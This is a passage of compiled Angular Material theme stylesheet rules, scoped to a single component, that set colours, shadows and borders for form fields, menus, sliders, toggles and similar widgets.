    .mat-datepicker-toggle-active[_ngcontent-ieb-c9] {
      color: #009688
    }

    .mat-datepicker-toggle-active.mat-accent[_ngcontent-ieb-c9] {
      color: #2196f3
    }

    .mat-datepicker-toggle-active.mat-warn[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-dialog-container[_ngcontent-ieb-c9] {
      box-shadow: 0 11px 15px -7px rgba(0, 0, 0, .2), 0 24px 38px 3px rgba(0, 0, 0, .14), 0 9px 46px 8px rgba(0, 0, 0, .12);
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-divider[_ngcontent-ieb-c9] {
      border-top-color: rgba(0, 0, 0, .12)
    }

    .mat-divider-vertical[_ngcontent-ieb-c9] {
      border-right-color: rgba(0, 0, 0, .12)
    }

    .mat-expansion-panel[_ngcontent-ieb-c9] {
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-expansion-panel[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 3px 1px -2px rgba(0, 0, 0, .2), 0 2px 2px 0 rgba(0, 0, 0, .14), 0 1px 5px 0 rgba(0, 0, 0, .12)
    }

    .mat-action-row[_ngcontent-ieb-c9] {
      border-top-color: rgba(0, 0, 0, .12)
    }

    .mat-expansion-panel[_ngcontent-ieb-c9]:not(.mat-expanded) .mat-expansion-panel-header[_ngcontent-ieb-c9]:not([aria-disabled=true]).cdk-keyboard-focused,
    .mat-expansion-panel[_ngcontent-ieb-c9]:not(.mat-expanded) .mat-expansion-panel-header[_ngcontent-ieb-c9]:not([aria-disabled=true]).cdk-program-focused,
    .mat-expansion-panel[_ngcontent-ieb-c9]:not(.mat-expanded) .mat-expansion-panel-header[_ngcontent-ieb-c9]:not([aria-disabled=true]):hover {
      background: rgba(0, 0, 0, .04)
    }

    @media (hover:none) {
      .mat-expansion-panel[_ngcontent-ieb-c9]:not(.mat-expanded):not([aria-disabled=true]) .mat-expansion-panel-header[_ngcontent-ieb-c9]:hover {
        background: #fff
      }
    }

    .mat-expansion-panel-header-title[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87)
    }

    .mat-expansion-indicator[_ngcontent-ieb-c9]::after,
    .mat-expansion-panel-header-description[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-expansion-panel-header[aria-disabled=true][_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .26)
    }

    .mat-expansion-panel-header[aria-disabled=true][_ngcontent-ieb-c9] .mat-expansion-panel-header-description[_ngcontent-ieb-c9],
    .mat-expansion-panel-header[aria-disabled=true][_ngcontent-ieb-c9] .mat-expansion-panel-header-title[_ngcontent-ieb-c9] {
      color: inherit
    }

    .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-hint[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .6)
    }

    .mat-form-field.mat-focused[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      color: #009688
    }

    .mat-form-field.mat-focused[_ngcontent-ieb-c9] .mat-form-field-label.mat-accent[_ngcontent-ieb-c9] {
      color: #2196f3
    }

    .mat-form-field.mat-focused[_ngcontent-ieb-c9] .mat-form-field-label.mat-warn[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-focused[_ngcontent-ieb-c9] .mat-form-field-required-marker[_ngcontent-ieb-c9] {
      color: #2196f3
    }

    .mat-form-field-ripple[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .87)
    }

    .mat-form-field.mat-focused[_ngcontent-ieb-c9] .mat-form-field-ripple[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-form-field.mat-focused[_ngcontent-ieb-c9] .mat-form-field-ripple.mat-accent[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-form-field.mat-focused[_ngcontent-ieb-c9] .mat-form-field-ripple.mat-warn[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-form-field-type-mat-native-select.mat-focused[_ngcontent-ieb-c9]:not(.mat-form-field-invalid) .mat-form-field-infix[_ngcontent-ieb-c9]::after {
      color: #009688
    }

    .mat-form-field-type-mat-native-select.mat-focused[_ngcontent-ieb-c9]:not(.mat-form-field-invalid).mat-accent .mat-form-field-infix[_ngcontent-ieb-c9]::after {
      color: #2196f3
    }

    .mat-form-field-type-mat-native-select.mat-focused[_ngcontent-ieb-c9]:not(.mat-form-field-invalid).mat-warn .mat-form-field-infix[_ngcontent-ieb-c9]::after,
    .mat-form-field.mat-form-field-invalid[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-form-field.mat-form-field-invalid[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] .mat-form-field-required-marker[_ngcontent-ieb-c9],
    .mat-form-field.mat-form-field-invalid[_ngcontent-ieb-c9] .mat-form-field-label.mat-accent[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-form-field.mat-form-field-invalid[_ngcontent-ieb-c9] .mat-form-field-ripple[_ngcontent-ieb-c9],
    .mat-form-field.mat-form-field-invalid[_ngcontent-ieb-c9] .mat-form-field-ripple.mat-accent[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-error[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-form-field-appearance-legacy[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-form-field-appearance-legacy[_ngcontent-ieb-c9] .mat-hint[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-form-field-appearance-legacy[_ngcontent-ieb-c9] .mat-form-field-underline[_ngcontent-ieb-c9] {
      bottom: 1.25em;
      background-color: rgba(0, 0, 0, .42)
    }

    .mat-form-field-appearance-legacy.mat-form-field-disabled[_ngcontent-ieb-c9] .mat-form-field-underline[_ngcontent-ieb-c9] {
      background-image: linear-gradient(to right, rgba(0, 0, 0, .42) 0, rgba(0, 0, 0, .42) 33%, transparent 0);
      background-size: 4px 100%;
      background-repeat: repeat-x
    }

    .mat-form-field-appearance-standard[_ngcontent-ieb-c9] .mat-form-field-underline[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .42)
    }

    .mat-form-field-appearance-standard.mat-form-field-disabled[_ngcontent-ieb-c9] .mat-form-field-underline[_ngcontent-ieb-c9] {
      background-image: linear-gradient(to right, rgba(0, 0, 0, .42) 0, rgba(0, 0, 0, .42) 33%, transparent 0);
      background-size: 4px 100%;
      background-repeat: repeat-x
    }

    .mat-form-field-appearance-fill[_ngcontent-ieb-c9] .mat-form-field-flex[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .04)
    }

    .mat-form-field-appearance-fill.mat-form-field-disabled[_ngcontent-ieb-c9] .mat-form-field-flex[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .02)
    }

    .mat-form-field-appearance-fill[_ngcontent-ieb-c9] .mat-form-field-underline[_ngcontent-ieb-c9]::before {
      background-color: rgba(0, 0, 0, .42)
    }

    .mat-form-field-appearance-fill.mat-form-field-disabled[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-form-field-appearance-fill.mat-form-field-disabled[_ngcontent-ieb-c9] .mat-form-field-underline[_ngcontent-ieb-c9]::before {
      background-color: transparent
    }

    .mat-form-field-appearance-outline[_ngcontent-ieb-c9] .mat-form-field-outline[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .12)
    }

    .mat-form-field-appearance-outline[_ngcontent-ieb-c9] .mat-form-field-outline-thick[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87)
    }

    .mat-form-field-appearance-outline.mat-focused[_ngcontent-ieb-c9] .mat-form-field-outline-thick[_ngcontent-ieb-c9] {
      color: #009688
    }

    .mat-form-field-appearance-outline.mat-focused.mat-accent[_ngcontent-ieb-c9] .mat-form-field-outline-thick[_ngcontent-ieb-c9] {
      color: #2196f3
    }

    .mat-form-field-appearance-outline.mat-focused.mat-warn[_ngcontent-ieb-c9] .mat-form-field-outline-thick[_ngcontent-ieb-c9],
    .mat-form-field-appearance-outline.mat-form-field-invalid.mat-form-field-invalid[_ngcontent-ieb-c9] .mat-form-field-outline-thick[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-form-field-appearance-outline.mat-form-field-disabled[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-form-field-appearance-outline.mat-form-field-disabled[_ngcontent-ieb-c9] .mat-form-field-outline[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .06)
    }

    .mat-icon.mat-primary[_ngcontent-ieb-c9] {
      color: #009688
    }

    .mat-icon.mat-accent[_ngcontent-ieb-c9] {
      color: #2196f3
    }

    .mat-icon.mat-warn[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-form-field-type-mat-native-select[_ngcontent-ieb-c9] .mat-form-field-infix[_ngcontent-ieb-c9]::after {
      color: rgba(0, 0, 0, .54)
    }

    .mat-form-field-type-mat-native-select.mat-form-field-disabled[_ngcontent-ieb-c9] .mat-form-field-infix[_ngcontent-ieb-c9]::after,
    .mat-input-element[_ngcontent-ieb-c9]:disabled {
      color: rgba(0, 0, 0, .38)
    }

    .mat-input-element[_ngcontent-ieb-c9] {
      caret-color: #009688
    }

    .mat-input-element[_ngcontent-ieb-c9]::-ms-input-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-input-element[_ngcontent-ieb-c9]::placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-input-element[_ngcontent-ieb-c9]::-moz-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-input-element[_ngcontent-ieb-c9]::-webkit-input-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-input-element[_ngcontent-ieb-c9]:-ms-input-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-accent[_ngcontent-ieb-c9] .mat-input-element[_ngcontent-ieb-c9] {
      caret-color: #2196f3
    }

    .mat-form-field-invalid[_ngcontent-ieb-c9] .mat-input-element[_ngcontent-ieb-c9],
    .mat-warn[_ngcontent-ieb-c9] .mat-input-element[_ngcontent-ieb-c9] {
      caret-color: #f44336
    }

    .mat-form-field-type-mat-native-select.mat-form-field-invalid[_ngcontent-ieb-c9] .mat-form-field-infix[_ngcontent-ieb-c9]::after {
      color: #f44336
    }

    .mat-list-base[_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9],
    .mat-list-base[_ngcontent-ieb-c9] .mat-list-option[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87)
    }

    .mat-list-base[_ngcontent-ieb-c9] .mat-subheader[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 14px;
      font-weight: 500;
      color: rgba(0, 0, 0, .54)
    }

    .mat-list-item-disabled[_ngcontent-ieb-c9] {
      background-color: #eee
    }

    .mat-action-list[_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9]:focus,
    .mat-action-list[_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9]:hover,
    .mat-list-option[_ngcontent-ieb-c9]:focus,
    .mat-list-option[_ngcontent-ieb-c9]:hover,
    .mat-nav-list[_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9]:focus,
    .mat-nav-list[_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9]:hover {
      background: rgba(0, 0, 0, .04)
    }

    .mat-menu-panel[_ngcontent-ieb-c9] {
      background: #fff
    }

    .mat-menu-panel[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12)
    }

    .mat-menu-item[_ngcontent-ieb-c9] {
      background: 0 0;
      color: rgba(0, 0, 0, .87)
    }

    .mat-menu-item[disabled][_ngcontent-ieb-c9],
    .mat-menu-item[disabled][_ngcontent-ieb-c9]::after {
      color: rgba(0, 0, 0, .38)
    }

    .mat-menu-item[_ngcontent-ieb-c9] .mat-icon-no-color[_ngcontent-ieb-c9],
    .mat-menu-item-submenu-trigger[_ngcontent-ieb-c9]::after {
      color: rgba(0, 0, 0, .54)
    }

    .mat-menu-item-highlighted[_ngcontent-ieb-c9]:not([disabled]),
    .mat-menu-item.cdk-keyboard-focused[_ngcontent-ieb-c9]:not([disabled]),
    .mat-menu-item.cdk-program-focused[_ngcontent-ieb-c9]:not([disabled]),
    .mat-menu-item[_ngcontent-ieb-c9]:hover:not([disabled]) {
      background: rgba(0, 0, 0, .04)
    }

    .mat-paginator[_ngcontent-ieb-c9] {
      background: #fff
    }

    .mat-paginator[_ngcontent-ieb-c9],
    .mat-paginator-page-size[_ngcontent-ieb-c9] .mat-select-trigger[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-paginator-decrement[_ngcontent-ieb-c9],
    .mat-paginator-increment[_ngcontent-ieb-c9] {
      border-top: 2px solid rgba(0, 0, 0, .54);
      border-right: 2px solid rgba(0, 0, 0, .54)
    }

    .mat-paginator-first[_ngcontent-ieb-c9],
    .mat-paginator-last[_ngcontent-ieb-c9] {
      border-top: 2px solid rgba(0, 0, 0, .54)
    }

    .mat-icon-button[disabled][_ngcontent-ieb-c9] .mat-paginator-decrement[_ngcontent-ieb-c9],
    .mat-icon-button[disabled][_ngcontent-ieb-c9] .mat-paginator-first[_ngcontent-ieb-c9],
    .mat-icon-button[disabled][_ngcontent-ieb-c9] .mat-paginator-increment[_ngcontent-ieb-c9],
    .mat-icon-button[disabled][_ngcontent-ieb-c9] .mat-paginator-last[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-progress-bar-background[_ngcontent-ieb-c9] {
      fill: #b2dfdb
    }

    .mat-progress-bar-buffer[_ngcontent-ieb-c9] {
      background-color: #b2dfdb
    }

    .mat-progress-bar-fill[_ngcontent-ieb-c9]::after {
      background-color: #009688
    }

    .mat-progress-bar.mat-accent[_ngcontent-ieb-c9] .mat-progress-bar-background[_ngcontent-ieb-c9] {
      fill: #bbdefb
    }

    .mat-progress-bar.mat-accent[_ngcontent-ieb-c9] .mat-progress-bar-buffer[_ngcontent-ieb-c9] {
      background-color: #bbdefb
    }

    .mat-progress-bar.mat-accent[_ngcontent-ieb-c9] .mat-progress-bar-fill[_ngcontent-ieb-c9]::after {
      background-color: #2196f3
    }

    .mat-progress-bar.mat-warn[_ngcontent-ieb-c9] .mat-progress-bar-background[_ngcontent-ieb-c9] {
      fill: #ffcdd2
    }

    .mat-progress-bar.mat-warn[_ngcontent-ieb-c9] .mat-progress-bar-buffer[_ngcontent-ieb-c9] {
      background-color: #ffcdd2
    }

    .mat-progress-bar.mat-warn[_ngcontent-ieb-c9] .mat-progress-bar-fill[_ngcontent-ieb-c9]::after {
      background-color: #f44336
    }

    .mat-progress-spinner[_ngcontent-ieb-c9] circle[_ngcontent-ieb-c9],
    .mat-spinner[_ngcontent-ieb-c9] circle[_ngcontent-ieb-c9] {
      stroke: #009688
    }

    .mat-progress-spinner.mat-accent[_ngcontent-ieb-c9] circle[_ngcontent-ieb-c9],
    .mat-spinner.mat-accent[_ngcontent-ieb-c9] circle[_ngcontent-ieb-c9] {
      stroke: #2196f3
    }

    .mat-progress-spinner.mat-warn[_ngcontent-ieb-c9] circle[_ngcontent-ieb-c9],
    .mat-spinner.mat-warn[_ngcontent-ieb-c9] circle[_ngcontent-ieb-c9] {
      stroke: #f44336
    }

    .mat-radio-outer-circle[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .54)
    }

    .mat-radio-button.mat-primary.mat-radio-checked[_ngcontent-ieb-c9] .mat-radio-outer-circle[_ngcontent-ieb-c9] {
      border-color: #009688
    }

    .mat-radio-button.mat-primary[_ngcontent-ieb-c9] .mat-radio-inner-circle[_ngcontent-ieb-c9],
    .mat-radio-button.mat-primary[_ngcontent-ieb-c9] .mat-radio-ripple[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9]:not(.mat-radio-persistent-ripple),
    .mat-radio-button.mat-primary.mat-radio-checked[_ngcontent-ieb-c9] .mat-radio-persistent-ripple[_ngcontent-ieb-c9],
    .mat-radio-button.mat-primary[_ngcontent-ieb-c9]:active .mat-radio-persistent-ripple[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-radio-button.mat-accent.mat-radio-checked[_ngcontent-ieb-c9] .mat-radio-outer-circle[_ngcontent-ieb-c9] {
      border-color: #2196f3
    }

    .mat-radio-button.mat-accent[_ngcontent-ieb-c9] .mat-radio-inner-circle[_ngcontent-ieb-c9],
    .mat-radio-button.mat-accent[_ngcontent-ieb-c9] .mat-radio-ripple[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9]:not(.mat-radio-persistent-ripple),
    .mat-radio-button.mat-accent.mat-radio-checked[_ngcontent-ieb-c9] .mat-radio-persistent-ripple[_ngcontent-ieb-c9],
    .mat-radio-button.mat-accent[_ngcontent-ieb-c9]:active .mat-radio-persistent-ripple[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-radio-button.mat-warn.mat-radio-checked[_ngcontent-ieb-c9] .mat-radio-outer-circle[_ngcontent-ieb-c9] {
      border-color: #f44336
    }

    .mat-radio-button.mat-warn[_ngcontent-ieb-c9] .mat-radio-inner-circle[_ngcontent-ieb-c9],
    .mat-radio-button.mat-warn[_ngcontent-ieb-c9] .mat-radio-ripple[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9]:not(.mat-radio-persistent-ripple),
    .mat-radio-button.mat-warn.mat-radio-checked[_ngcontent-ieb-c9] .mat-radio-persistent-ripple[_ngcontent-ieb-c9],
    .mat-radio-button.mat-warn[_ngcontent-ieb-c9]:active .mat-radio-persistent-ripple[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-radio-button.mat-radio-disabled[_ngcontent-ieb-c9] .mat-radio-outer-circle[_ngcontent-ieb-c9],
    .mat-radio-button.mat-radio-disabled.mat-radio-checked[_ngcontent-ieb-c9] .mat-radio-outer-circle[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-radio-button.mat-radio-disabled[_ngcontent-ieb-c9] .mat-radio-inner-circle[_ngcontent-ieb-c9],
    .mat-radio-button.mat-radio-disabled[_ngcontent-ieb-c9] .mat-radio-ripple[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .38)
    }

    .mat-radio-button.mat-radio-disabled[_ngcontent-ieb-c9] .mat-radio-label-content[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-radio-button[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: #000
    }

    .mat-select-value[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87)
    }

    .mat-select-placeholder[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .42)
    }

    .mat-select-disabled[_ngcontent-ieb-c9] .mat-select-value[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-select-arrow[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-select-panel[_ngcontent-ieb-c9] {
      background: #fff
    }

    .mat-select-panel[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12)
    }

    .mat-select-panel[_ngcontent-ieb-c9] .mat-option.mat-selected[_ngcontent-ieb-c9]:not(.mat-option-multiple) {
      background: rgba(0, 0, 0, .12)
    }

    .mat-form-field.mat-focused.mat-primary[_ngcontent-ieb-c9] .mat-select-arrow[_ngcontent-ieb-c9] {
      color: #009688
    }

    .mat-form-field.mat-focused.mat-accent[_ngcontent-ieb-c9] .mat-select-arrow[_ngcontent-ieb-c9] {
      color: #2196f3
    }

    .mat-form-field[_ngcontent-ieb-c9] .mat-select.mat-select-invalid[_ngcontent-ieb-c9] .mat-select-arrow[_ngcontent-ieb-c9],
    .mat-form-field.mat-focused.mat-warn[_ngcontent-ieb-c9] .mat-select-arrow[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-form-field[_ngcontent-ieb-c9] .mat-select.mat-select-disabled[_ngcontent-ieb-c9] .mat-select-arrow[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-drawer-container[_ngcontent-ieb-c9] {
      background-color: #fafafa;
      color: rgba(0, 0, 0, .87)
    }

    .mat-drawer[_ngcontent-ieb-c9] {
      background-color: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-drawer.mat-drawer-push[_ngcontent-ieb-c9] {
      background-color: #fff
    }

    .mat-drawer[_ngcontent-ieb-c9]:not(.mat-drawer-side) {
      box-shadow: 0 8px 10px -5px rgba(0, 0, 0, .2), 0 16px 24px 2px rgba(0, 0, 0, .14), 0 6px 30px 5px rgba(0, 0, 0, .12)
    }

    .mat-drawer-side[_ngcontent-ieb-c9] {
      border-right: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-drawer-side.mat-drawer-end[_ngcontent-ieb-c9],
    [dir=rtl][_ngcontent-ieb-c9] .mat-drawer-side[_ngcontent-ieb-c9] {
      border-left: 1px solid rgba(0, 0, 0, .12);
      border-right: none
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-drawer-side.mat-drawer-end[_ngcontent-ieb-c9] {
      border-left: none;
      border-right: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-drawer-backdrop.mat-drawer-shown[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .6)
    }

    .mat-slide-toggle.mat-checked[_ngcontent-ieb-c9] .mat-slide-toggle-thumb[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-slide-toggle.mat-checked[_ngcontent-ieb-c9] .mat-slide-toggle-bar[_ngcontent-ieb-c9] {
      background-color: rgba(33, 150, 243, .54)
    }

    .mat-slide-toggle.mat-checked[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-slide-toggle.mat-primary.mat-checked[_ngcontent-ieb-c9] .mat-slide-toggle-thumb[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-slide-toggle.mat-primary.mat-checked[_ngcontent-ieb-c9] .mat-slide-toggle-bar[_ngcontent-ieb-c9] {
      background-color: rgba(0, 150, 136, .54)
    }

    .mat-slide-toggle.mat-primary.mat-checked[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-slide-toggle.mat-warn.mat-checked[_ngcontent-ieb-c9] .mat-slide-toggle-thumb[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-slide-toggle.mat-warn.mat-checked[_ngcontent-ieb-c9] .mat-slide-toggle-bar[_ngcontent-ieb-c9] {
      background-color: rgba(244, 67, 54, .54)
    }

    .mat-slide-toggle.mat-warn.mat-checked[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-slide-toggle[_ngcontent-ieb-c9]:not(.mat-checked) .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: #000
    }

    .mat-slide-toggle-thumb[_ngcontent-ieb-c9] {
      box-shadow: 0 2px 1px -1px rgba(0, 0, 0, .2), 0 1px 1px 0 rgba(0, 0, 0, .14), 0 1px 3px 0 rgba(0, 0, 0, .12);
      background-color: #fafafa
    }

    .mat-slide-toggle-bar[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .38)
    }

    .mat-slider-track-background[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .26)
    }

    .mat-primary[_ngcontent-ieb-c9] .mat-slider-thumb[_ngcontent-ieb-c9],
    .mat-primary[_ngcontent-ieb-c9] .mat-slider-thumb-label[_ngcontent-ieb-c9],
    .mat-primary[_ngcontent-ieb-c9] .mat-slider-track-fill[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-primary[_ngcontent-ieb-c9] .mat-slider-thumb-label-text[_ngcontent-ieb-c9] {
      color: #fff
    }

    .mat-accent[_ngcontent-ieb-c9] .mat-slider-thumb[_ngcontent-ieb-c9],
    .mat-accent[_ngcontent-ieb-c9] .mat-slider-thumb-label[_ngcontent-ieb-c9],
    .mat-accent[_ngcontent-ieb-c9] .mat-slider-track-fill[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-accent[_ngcontent-ieb-c9] .mat-slider-thumb-label-text[_ngcontent-ieb-c9] {
      color: #fff
    }

    .mat-warn[_ngcontent-ieb-c9] .mat-slider-thumb[_ngcontent-ieb-c9],
    .mat-warn[_ngcontent-ieb-c9] .mat-slider-thumb-label[_ngcontent-ieb-c9],
    .mat-warn[_ngcontent-ieb-c9] .mat-slider-track-fill[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-warn[_ngcontent-ieb-c9] .mat-slider-thumb-label-text[_ngcontent-ieb-c9] {
      color: #fff
    }

    .mat-slider-focus-ring[_ngcontent-ieb-c9] {
      background-color: rgba(33, 150, 243, .2)
    }

    .cdk-focused[_ngcontent-ieb-c9] .mat-slider-track-background[_ngcontent-ieb-c9],
    .mat-slider[_ngcontent-ieb-c9]:hover .mat-slider-track-background[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .38)
    }

    .mat-slider-disabled[_ngcontent-ieb-c9] .mat-slider-thumb[_ngcontent-ieb-c9],
    .mat-slider-disabled[_ngcontent-ieb-c9] .mat-slider-track-background[_ngcontent-ieb-c9],
    .mat-slider-disabled[_ngcontent-ieb-c9] .mat-slider-track-fill[_ngcontent-ieb-c9],
    .mat-slider-disabled[_ngcontent-ieb-c9]:hover .mat-slider-track-background[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .26)
    }

    .mat-slider-min-value[_ngcontent-ieb-c9] .mat-slider-focus-ring[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .12)
    }

    .mat-slider-min-value.mat-slider-thumb-label-showing[_ngcontent-ieb-c9] .mat-slider-thumb[_ngcontent-ieb-c9],
    .mat-slider-min-value.mat-slider-thumb-label-showing[_ngcontent-ieb-c9] .mat-slider-thumb-label[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .87)
    }

    .mat-slider-min-value.mat-slider-thumb-label-showing.cdk-focused[_ngcontent-ieb-c9] .mat-slider-thumb[_ngcontent-ieb-c9],
    .mat-slider-min-value.mat-slider-thumb-label-showing.cdk-focused[_ngcontent-ieb-c9] .mat-slider-thumb-label[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .26)
    }

    .mat-slider-min-value[_ngcontent-ieb-c9]:not(.mat-slider-thumb-label-showing) .mat-slider-thumb[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .26);
      background-color: transparent
    }

    .mat-slider-min-value[_ngcontent-ieb-c9]:not(.mat-slider-thumb-label-showing).cdk-focused .mat-slider-thumb[_ngcontent-ieb-c9],
    .mat-slider-min-value[_ngcontent-ieb-c9]:not(.mat-slider-thumb-label-showing):hover .mat-slider-thumb[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-slider-min-value[_ngcontent-ieb-c9]:not(.mat-slider-thumb-label-showing).cdk-focused.mat-slider-disabled .mat-slider-thumb[_ngcontent-ieb-c9],
    .mat-slider-min-value[_ngcontent-ieb-c9]:not(.mat-slider-thumb-label-showing):hover.mat-slider-disabled .mat-slider-thumb[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .26)
    }

    .mat-slider-has-ticks[_ngcontent-ieb-c9] .mat-slider-wrapper[_ngcontent-ieb-c9]::after {
      border-color: rgba(0, 0, 0, .7)
    }

    .mat-slider-horizontal[_ngcontent-ieb-c9] .mat-slider-ticks[_ngcontent-ieb-c9] {
      background-image: repeating-linear-gradient(to right, rgba(0, 0, 0, .7), rgba(0, 0, 0, .7) 2px, transparent 0, transparent);
      background-image: -moz-repeating-linear-gradient(.0001deg, rgba(0, 0, 0, .7), rgba(0, 0, 0, .7) 2px, transparent 0, transparent)
    }

    .mat-slider-vertical[_ngcontent-ieb-c9] .mat-slider-ticks[_ngcontent-ieb-c9] {
      background-image: repeating-linear-gradient(to bottom, rgba(0, 0, 0, .7), rgba(0, 0, 0, .7) 2px, transparent 0, transparent)
    }

    .mat-step-header.cdk-keyboard-focused[_ngcontent-ieb-c9],
    .mat-step-header.cdk-program-focused[_ngcontent-ieb-c9],
    .mat-step-header[_ngcontent-ieb-c9]:hover {
      background-color: rgba(0, 0, 0, .04)
    }

    @media (hover:none) {
      .mat-step-header[_ngcontent-ieb-c9]:hover {
        background: 0 0
      }
    }

    .mat-step-header[_ngcontent-ieb-c9] .mat-step-label[_ngcontent-ieb-c9],
    .mat-step-header[_ngcontent-ieb-c9] .mat-step-optional[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-step-header[_ngcontent-ieb-c9] .mat-step-icon[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .54);
      color: #fff
    }

    .mat-step-header[_ngcontent-ieb-c9] .mat-step-icon-selected[_ngcontent-ieb-c9],
    .mat-step-header[_ngcontent-ieb-c9] .mat-step-icon-state-done[_ngcontent-ieb-c9],
